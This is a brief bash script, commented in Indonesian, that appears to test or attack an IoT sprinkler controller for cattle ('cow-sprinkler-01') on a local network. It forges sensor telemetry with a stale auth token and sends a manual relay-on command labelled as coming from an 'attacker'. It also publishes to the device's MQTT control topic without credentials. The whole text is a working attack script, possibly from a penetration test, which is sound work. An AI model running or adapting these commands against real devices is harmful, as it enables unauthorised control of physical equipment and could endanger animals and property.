#!/bin/bash
T=sc-[DISAMARKAN]
B=http://192.168.12.5
echo "waktu=$(date -Is) host=$(hostname) ip=$(hostname -I)"
echo "1) injeksi telemetri memakai bentuk payload sensor (validMask+t1), token lama"
curl -s -o /tmp/a1 -w "   HTTP %{http_code}\n" -X PUT "$B/devices/cow-sprinkler-01/telemetry/latest?auth=$T" -H 'Content-Type: application/json' -d '{"t1":41,"t2":41,"t3":41,"t4":41,"t5":41,"t6":41,"h1":150,"h2":150,"h3":150,"h4":150,"validMask":63}'
head -c 160 /tmp/a1; echo
echo "2) perintah kontrol manual dengan token lama"
curl -s -o /tmp/a2 -w "   HTTP %{http_code}\n" -X PUT "$B/devices/cow-sprinkler-01/control?auth=$T" -H 'Content-Type: application/json' -d '{"mode":"manual","manualSsr":"on","updatedBy":"attacker"}'
head -c 160 /tmp/a2; echo
echo "3) MQTT publish topik kontrol tanpa kredensial"
timeout 6 mosquitto_pub -h 192.168.12.5 -p 1883 -t 'cow-sprinkler-01/control' -m '{"mode":"manual","manualSsr":"on"}' 2>&1 || echo "   mosquitto_pub tidak tersedia"
